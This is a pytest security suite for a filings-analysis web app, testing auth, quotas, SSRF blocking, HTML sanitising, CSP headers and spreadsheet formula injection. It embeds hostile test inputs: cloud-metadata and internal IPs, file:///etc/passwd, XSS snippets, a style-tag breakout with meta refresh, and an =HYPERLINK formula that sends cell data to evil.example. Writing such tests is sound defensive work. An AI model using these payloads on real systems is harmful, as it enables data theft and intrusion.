"""Security of the public site: accounts and quotas, the admin, the AI key, private documents, addresses users paste,
the document view, sizes and limits. No network: Supabase and the outside world are simulated."""
import hashlib
import json
import socket

import httpx
import jwt
import pytest
from cryptography.hazmat.primitives.asymmetric import ec
from fastapi.testclient import TestClient

import auth
import make_s1
import server
import usage
from analyst import ai, config, ixbrl, pipeline, sources, xlsx_export
from test_exports import sheets

AID = "0123456789abcdef"


@pytest.fixture
def jobs(monkeypatch):
    """Jobs are recorded, not run."""
    started = []
    monkeypatch.setattr(config, "MAX_JOBS_PER_USER", 100)
    monkeypatch.setattr(server.pool, "submit", lambda f, *a: started.append(a))
    monkeypatch.setattr(server, "jobs", {})
    return started


@pytest.fixture
def doc(monkeypatch, tmp_path):
    monkeypatch.setattr(pipeline, "DOCS", tmp_path / "docs")
    return pipeline.run({"kind": "upload", "data": make_s1.s1().encode(), "lang": "en"}, "alice", lambda *_: None)


# ---------------------------------------------------------------- accounts and quotas

def test_everything_that_costs_needs_an_account(jobs):
    c = TestClient(server.app)
    assert c.get("/api/search", params={"q": "nvidia"}).status_code == 401
    assert c.get("/api/documents", params={"query": "NVDA"}).status_code == 401
    assert c.get("/api/original", params={"query": "NVDA"}).status_code == 401
    for path, body in (("/api/analyze", {"kind": "sec", "query": "MSFT"}), ("/api/relang", {"id": AID, "lang": "it"}),
                       ("/api/context", {"id": AID})):
        assert c.post(path, json=body).status_code == 401, path
    assert c.post("/api/upload", files={"file": ("a.pdf", b"%PDF-1.4")}).status_code == 401
    assert c.post("/api/analyze", json={"kind": "sec", "query": "MSFT"}, headers={"Authorization": "Bearer forged"}).status_code == 401
    assert not jobs


def test_five_readings_and_three_ai_contexts_a_day(jobs, signed_in, doc, monkeypatch):
    monkeypatch.setattr(config, "OPENROUTER_API_KEY", "sk-or-test")
    c = TestClient(server.app, headers=signed_in("carol"))
    for i in range(5):
        assert c.post("/api/analyze", json={"kind": "sec", "query": f"T{i}"}).status_code == 200
    r = c.post("/api/analyze", json={"kind": "sec", "query": "ONE-MORE"})
    assert r.status_code == 429 and "midnight" in r.json()["detail"]
    for i in range(3):
        assert c.post("/api/context", json={"id": doc["id"], "notes": str(i)}).status_code == 200
    assert c.post("/api/context", json={"id": doc["id"], "notes": "4"}).status_code == 429
    st = c.get("/api/status").json()["user"]
    assert st["readings"] == {"used": 5, "limit": 5} and st["ai"] == {"used": 3, "limit": 3}
    # another user has their own quota
    assert TestClient(server.app, headers=signed_in("dave")).post("/api/analyze", json={"kind": "sec", "query": "X"}).status_code == 200


def test_the_admin_has_no_limits_and_only_the_server_decides_who_is_admin(jobs, signed_in, monkeypatch):
    c = TestClient(server.app, headers=signed_in("owner", "admin"))
    for i in range(12):
        assert c.post("/api/analyze", json={"kind": "sec", "query": f"T{i}"}).status_code == 200
    assert c.get("/api/status").json()["user"]["readings"]["limit"] is None
    # with real tokens: admin only when the account id is in FILINGIO_ADMIN_IDS, whatever the token's metadata says
    monkeypatch.undo()
    key = ec.generate_private_key(ec.SECP256R1())
    monkeypatch.setattr(config, "SUPABASE_URL", "https://proj.supabase.co")
    monkeypatch.setattr(config, "ADMIN_IDS", {"owner-id"})
    jwk = jwt.algorithms.ECAlgorithm.to_jwk(key.public_key(), as_dict=True) | {"kid": "k1", "alg": "ES256", "use": "sig"}
    fetches = []
    monkeypatch.setattr(auth, "_fetch_jwks", lambda: fetches.append(1) or {"keys": [jwk]})
    monkeypatch.setattr(auth, "_keys", {})
    monkeypatch.setattr(auth, "_tried_at", 0.0)

    def token(sub, kid="k1", **extra):
        claims = {"sub": sub, "aud": "authenticated", "iss": "https://proj.supabase.co/auth/v1", "role": "authenticated",
                  "exp": 4102444800, "email": f"{sub}@example.com", **extra}
        return jwt.encode(claims, key, algorithm="ES256", headers={"kid": kid})
    assert auth.verify(token("owner-id")).admin
    u = auth.verify(token("mallory", user_metadata={"role": "admin"}, app_metadata={"plan": "gold"}))
    assert not u.admin and u.plan == "free"                          # what a user can edit gives nothing
    assert auth.verify(token("paying", app_metadata={"plan": "pro"})).plan == "pro"
    assert auth.verify(token("x", aud="anon")) is None                # wrong audience
    assert auth.verify(token("x", iss="https://evil.supabase.co/auth/v1")) is None
    assert auth.verify(token("x", exp=1)) is None                     # expired
    assert auth.verify(token("x", is_anonymous=True)) is None         # anonymous sign-ins get nothing
    other = ec.generate_private_key(ec.SECP256R1())
    forged = jwt.encode({"sub": "owner-id", "aud": "authenticated", "iss": "https://proj.supabase.co/auth/v1",
                         "role": "authenticated", "exp": 4102444800}, other, algorithm="ES256")
    assert auth.verify(forged) is None                               # not signed by Supabase
    hs = jwt.encode({"sub": "owner-id", "aud": "authenticated", "iss": "https://proj.supabase.co/auth/v1",
                     "role": "authenticated", "exp": 4102444800}, "a-guessed-shared-secret-of-32-bytes", algorithm="HS256")
    assert auth.verify(hs) is None                                   # no symmetric tokens
    # tokens naming unknown keys cannot make the server fetch Supabase's keys again and again
    assert all(auth.verify(token("x", kid=f"bogus{i}")) is None for i in range(20))
    assert len(fetches) == 1
    assert auth.verify(token("owner-id")).admin                       # the known key keeps working


def test_a_failed_request_is_given_back(signed_in, monkeypatch, tmp_path):
    monkeypatch.setattr(pipeline, "DOCS", tmp_path / "docs")
    monkeypatch.setattr(server.pool, "submit", lambda f, *a: f(*a))           # run the job now
    monkeypatch.setattr(sources, "sec_latest", lambda *a: (_ for _ in ()).throw(sources.SourceError("SEC down")))
    c = TestClient(server.app, headers=signed_in("erin"))
    jid = c.post("/api/analyze", json={"kind": "sec", "query": "MSFT"}).json()["job"]
    assert c.get(f"/api/job/{jid}").json()["error"] == "SEC down"
    assert c.get("/api/status").json()["user"]["readings"]["used"] == 0
    assert TestClient(server.app, headers=signed_in("frank")).get(f"/api/job/{jid}").status_code == 404   # not their job


def test_the_ai_stops_for_the_day_at_the_spending_cap(jobs, signed_in, doc, monkeypatch):
    monkeypatch.setattr(config, "OPENROUTER_API_KEY", "sk-or-test")
    monkeypatch.setattr(config, "AI_DAILY_USD", 1.0)
    u = auth.User("gina", "", "free", False)
    usage.add_cost(u, 0.99)
    c = TestClient(server.app, headers=signed_in("gina"))
    assert c.get("/api/status").json()["ai"] is True
    assert c.post("/api/context", json={"id": doc["id"]}).status_code == 200
    usage.add_cost(u, 0.02)
    assert c.get("/api/status").json()["ai"] is False
    r = TestClient(server.app, headers=signed_in("owner", "admin")).post("/api/context", json={"id": doc["id"]})
    assert r.status_code == 429 and "tomorrow" in r.json()["detail"]          # the cap holds for everyone


def test_an_ai_call_billed_then_failed_still_counts(signed_in, doc, monkeypatch):
    monkeypatch.setattr(config, "OPENROUTER_API_KEY", "sk-or-test")
    monkeypatch.setattr(server.pool, "submit", lambda f, *a: f(*a))           # run the job now
    monkeypatch.setattr(ai.httpx, "post", lambda *a, **k: httpx.Response(200, json={
        "choices": [{"message": {"content": '{"summary": "cut'}, "finish_reason": "length"}], "usage": {"cost": 0.04}}))
    c = TestClient(server.app, headers=signed_in("hal"))
    jid = c.post("/api/context", json={"id": doc["id"], "web": False}).json()["job"]
    assert "cut short" in c.get(f"/api/job/{jid}").json()["error"]
    assert c.get("/api/status").json()["user"]["ai"]["used"] == 1            # not given back: it was paid for
    with usage._db() as con:
        assert usage._spent(con, usage.today()) == pytest.approx(0.04)       # and its cost counts toward the cap


def test_many_accounts_from_one_address_hit_the_ip_limit(jobs, signed_in, monkeypatch):
    monkeypatch.setattr(config, "READINGS_PER_HOUR", 7)
    codes = [TestClient(server.app, headers=signed_in(f"sock{i}")).post("/api/analyze", json={"kind": "sec", "query": f"Q{i}"}).status_code
             for i in range(9)]
    assert codes == [200] * 7 + [429] * 2
    assert TestClient(server.app, headers=signed_in("owner", "admin")).post("/api/analyze", json={"kind": "sec", "query": "Z"}).status_code == 200


def test_the_ai_key_never_reaches_the_page(signed_in, monkeypatch):
    monkeypatch.setattr(config, "OPENROUTER_API_KEY", "sk-or-v1-SECRET")
    monkeypatch.setattr(config, "SUPABASE_URL", "https://proj.supabase.co")
    monkeypatch.setattr(config, "SUPABASE_ANON_KEY", "anon-public-key")
    c = TestClient(server.app, headers=signed_in())
    for path in ("/", "/api/status", "/static/app.js", "/static/i18n.js"):
        assert "sk-or-v1-SECRET" not in c.get(path).text, path
    assert "anon-public-key" in c.get("/").text                   # the public key the page needs to sign in


# ---------------------------------------------------------------- private documents

def test_uploads_open_only_by_their_link_and_the_context_stays_personal(doc, signed_in, monkeypatch):
    c = TestClient(server.app)
    a = c.get(f"/api/doc/{doc['id']}").json()
    sha = hashlib.sha256(make_s1.s1().encode()).hexdigest()
    assert a["private"] and "req" not in a and "owner" not in a and sha not in json.dumps(a)
    assert 'name="robots" content="noindex"' in c.get(f"/a/{doc['id']}").text
    assert c.get("/api/recent").status_code == 404                   # no list of everyone's documents
    f = pipeline.DOCS / doc["id"] / "ctx" / f"{pipeline.owner_tag('alice')}.json"
    f.parent.mkdir(parents=True)
    f.write_text(json.dumps({"summary": "Alice's notes", "sections": [], "news": []}))
    assert TestClient(server.app, headers=signed_in("alice")).get(f"/api/doc/{doc['id']}/context").json()["summary"] == "Alice's notes"
    assert TestClient(server.app, headers=signed_in("bob")).get(f"/api/doc/{doc['id']}/context").status_code == 404
    assert "Alice's notes" not in c.get(f"/api/doc/{doc['id']}").text


def test_old_private_analyses_are_swept(doc, monkeypatch):
    import os
    import time
    d = pipeline.DOCS / doc["id"]
    old = time.time() - 8 * 86400
    os.utime(d / "analysis.json", (old, old))
    pipeline.sweep()
    assert not d.exists()


# ---------------------------------------------------------------- addresses users paste (SSRF)

@pytest.mark.parametrize("ip", ["127.0.0.1", "10.0.0.5", "172.16.0.1", "192.168.1.1", "169.254.169.254", "100.64.0.1", "0.0.0.0",
                                "::1", "fd00::1", "fe80::1", "::ffff:127.0.0.1", "2002:7f00:1::", "64:ff9b::a9fe:a9fe", "224.0.0.1"])
def test_internal_addresses_are_refused(ip, monkeypatch):
    assert not sources.public_ip(ip)
    monkeypatch.setattr(socket, "getaddrinfo", lambda *a, **k: [(None, None, None, "", (ip, 80))])
    monkeypatch.setattr(sources, "_client", httpx.Client(transport=httpx.MockTransport(lambda r: pytest.fail("connected"))))
    with pytest.raises(sources.SourceError, match="not allowed"):
        sources._get("http://looks-public.example/x", max_bytes=1000, seconds=5, public=True)


def test_a_public_address_is_pinned_and_every_redirect_checked(monkeypatch):
    dns = {"docs.example.com": "93.184.216.34", "metadata.example.com": "169.254.169.254"}
    monkeypatch.setattr(socket, "getaddrinfo", lambda host, *a, **k: [(None, None, None, "", (dns[host], 443))])
    seen = []

    def handler(req: httpx.Request):
        seen.append((str(req.url), req.headers["host"], req.extensions.get("sni_hostname")))
        if req.url.path == "/start":
            return httpx.Response(302, headers={"location": "https://metadata.example.com/latest/meta-data/"})
        return httpx.Response(200, content=b"ok")
    monkeypatch.setattr(sources, "_client", httpx.Client(transport=httpx.MockTransport(handler)))
    assert sources._get("https://docs.example.com/report.pdf", max_bytes=1000, seconds=5, public=True) == b"ok"
    assert seen[0] == ("https://93.184.216.34/report.pdf", "docs.example.com", "docs.example.com")   # connects to the IP checked
    with pytest.raises(sources.SourceError, match="not allowed"):
        sources._get("https://docs.example.com/start", max_bytes=1000, seconds=5, public=True)
    for bad in ("file:///etc/passwd", "ftp://docs.example.com/x", "https://docs.example.com:8443/x", "https://user:pw@docs.example.com/x"):
        with pytest.raises(sources.SourceError):
            sources._get(bad, max_bytes=1000, seconds=5, public=True)


def test_sec_downloads_stay_on_sec_gov(monkeypatch):
    def handler(req: httpx.Request):
        return httpx.Response(302, headers={"location": "http://169.254.169.254/"})
    monkeypatch.setattr(sources, "_client", httpx.Client(transport=httpx.MockTransport(handler)))
    monkeypatch.setattr(sources.time, "sleep", lambda s: None)
    with pytest.raises(sources.SourceError):
        sources._get("https://www.sec.gov/Archives/x.htm", max_bytes=1000, seconds=5, public=False)
    with pytest.raises(sources.SourceError):
        sources._get("https://www.sec.gov.evil.example/x", max_bytes=1000, seconds=5, public=False)


def test_asset_proxy_serves_only_sec_archive_images(monkeypatch):
    c = TestClient(server.app)
    monkeypatch.setattr(sources, "fetch", lambda u, **k: pytest.fail("fetched"))
    for u in ("https://evil.example/a.png", "https://www.sec.gov/Archives/edgar/data/1/000000000000000001/a.svg",
              "https://www.sec.gov@evil.example/Archives/edgar/data/1/000000000000000001/a.png",
              "https://www.sec.gov/Archives/edgar/data/1/000000000000000001/a.png?x=1"):
        assert c.get("/api/asset", params={"u": u}).status_code == 403, u
    monkeypatch.setattr(sources, "fetch", lambda u, **k: b"<svg onload=alert(1)>")
    assert c.get("/api/asset", params={"u": "https://www.sec.gov/Archives/edgar/data/1/000000000000000001/a.png"}).status_code == 415


# ---------------------------------------------------------------- the document view and the page

def test_document_view_runs_nothing_and_links_nowhere(doc):
    html = b"""<html><body><p onclick="x()">Revenue 1,000</p><script>alert(1)</script><iframe src="https://evil.example"></iframe>
      <a href="javascript:alert(1)">a</a><svg><a href="https://evil.example/phish"><text>Sign in</text></a></svg>
      <form action="https://evil.example"><input name="pw"></form><img src="https://evil.example/track.png" srcset="https://evil.example/x 2x"></body></html>"""
    d = ixbrl.parse(html, "https://example.com/", trusted=False)
    page = "".join(d.pages)
    for bad in ("<script", "onclick", "<iframe", "javascript:", "evil.example", "<form", "<input"):
        assert bad not in page, bad
    r = TestClient(server.app).get(f"/api/doc/{doc['id']}/view")
    csp = r.headers["content-security-policy"]
    assert "sandbox allow-same-origin" in csp and "default-src 'none'" in csp and "allow-scripts" not in csp
    assert "frame-ancestors 'self'" in csp and "form-action 'none'" in csp
    v = pipeline.DOCS / doc["id"] / "view.html"                  # the page gone (swept): not found, not a server error
    v.rename(v.with_suffix(".bak"))
    try:
        assert TestClient(server.app).get(f"/api/doc/{doc['id']}/view").status_code == 404
    finally:
        v.with_suffix(".bak").rename(v)


def test_security_headers_and_unknown_hosts(monkeypatch):
    c = TestClient(server.app)
    r = c.get("/")
    csp = r.headers["content-security-policy"]
    assert "script-src 'self'" in csp and "'unsafe-eval'" not in csp and "object-src 'none'" in csp and "frame-ancestors 'self'" in csp
    assert r.headers["x-content-type-options"] == "nosniff" and r.headers["x-frame-options"] == "SAMEORIGIN"
    assert c.get("/", headers={"Host": "rebind.attacker.example"}).status_code == 421    # unset: local names only
    monkeypatch.setattr(config, "HOSTS", ["filing.io", "www.filing.io"])
    assert c.get("/", headers={"Host": "filing.io"}).status_code == 200
    assert c.get("/", headers={"Host": "rebind.attacker.example"}).status_code == 421
    assert c.get("/healthz", headers={"Host": "10.0.0.2:8000"}).status_code == 200


def test_no_endpoint_changes_the_server(signed_in):
    c = TestClient(server.app, headers=signed_in("owner", "admin"))       # not even for an admin
    for path in ("/api/settings", "/api/quit", "/api/update", "/api/config"):
        assert c.post(path, json={}).status_code in (404, 405), path
    st = c.get("/api/status").json()
    assert set(st) == {"ai", "langs", "accounts", "user"} and "sec_user_agent" not in json.dumps(st)


def test_bodies_are_capped_before_they_are_read(signed_in, jobs):
    c = TestClient(server.app, headers=signed_in())
    r = c.post("/api/analyze", content=b"{}", headers={"Content-Type": "application/json", "Content-Length": str(10_000_000)})
    assert r.status_code == 413
    big = b"%PDF-1.4" + b"0" * (config.MAX_UPLOAD + 10)
    assert c.post("/api/upload", files={"file": ("a.pdf", big)}).status_code == 413
    assert c.get("/api/status").json()["user"]["readings"]["used"] == 0       # a refused upload is not counted
    assert c.post("/api/upload", files={"file": ("a.exe", b"MZ\x90\x00" * 100)}).status_code == 415


def test_posts_must_be_json_objects(signed_in, jobs):
    c = TestClient(server.app, headers=signed_in())
    for path in ("/api/analyze", "/api/relang", "/api/context"):
        assert c.post(path, content=b'{"kind": "sec"}', headers={"Content-Type": "text/plain"}).status_code == 415, path
        assert c.post(path, content=b"{not json", headers={"Content-Type": "application/json"}).status_code == 400, path
        assert c.post(path, json=["kind", "sec"]).status_code == 400, path
    assert c.post("/api/analyze", json={"kind": "sec", "query": "AAPL", "url": "https://evil.example/x.htm"}).status_code == 400
    assert c.post("/api/analyze", json={"kind": "url", "url": "file:///etc/passwd"}).status_code == 400
    assert c.post("/api/analyze", json={"kind": "market", "symbol": "BTC-USD"}).status_code == 400
    assert c.post("/api/context", json={"id": "../etc"}).status_code == 400


def test_huge_xml_from_a_user_keeps_the_parser_limits():
    deep = b"<html><body>" + b"<div>" * 300_000 + b"x" + b"</div>" * 300_000 + b"</body></html>"
    try:
        ixbrl.parse(deep, None, trusted=False)          # recovered or refused, but bounded: it returns or raises
    except Exception:
        pass


def test_workbook_keeps_document_text_as_text(monkeypatch, tmp_path):
    # a line printed in the document as a formula must not become one in the user's Excel
    monkeypatch.setattr(pipeline, "DOCS", tmp_path / "docs")
    monkeypatch.setattr(ai.config, "OPENROUTER_API_KEY", "")
    a = json.loads(json.dumps(pipeline.run({"kind": "upload", "data": make_s1.s1().encode(), "lang": "en"}, "tester", lambda *_: None)))
    evil = '=HYPERLINK("https://evil.example/?d="&A1,"Revenue")'
    a["title"] = evil
    next(iter(a["facts"].values()))["label"] = evil
    xml = "".join(sheets(xlsx_export.build(a)).values())
    assert "HYPERLINK" in xml and "<f>HYPERLINK" not in xml and "<f>=HYPERLINK" not in xml
    assert "<f>" in xml                                     # the workbook's own formulas (changes, free cash flow) stay


def test_a_documents_css_cannot_close_the_style_element(monkeypatch, tmp_path):
    view = pipeline.view_html([{"n": 1, "html": "<p>1</p>"}], 'p{}</style><meta http-equiv="refresh" content="0;url=https://evil.example">')
    assert "<meta http-equiv" not in view and view.count("</style>") == 1
    # end to end: an XHTML upload whose <style> hides the end tag in a CDATA section
    monkeypatch.setattr(pipeline, "DOCS", tmp_path / "docs")
    html = make_s1.s1().replace("<head>", '<head><style><![CDATA[</style><meta http-equiv="refresh" content="0;url=https://evil.example">]]></style>', 1)
    xhtml = '<?xml version="1.0" encoding="utf-8"?>\n' + html.replace("<html>", '<html xmlns="http://www.w3.org/1999/xhtml">', 1)
    for data in (html, xhtml):
        a = pipeline.run({"kind": "upload", "data": data.encode(), "lang": "en"}, "alice", lambda *_: None)
        assert "<meta http-equiv" not in (pipeline.DOCS / a["id"] / "view.html").read_text()
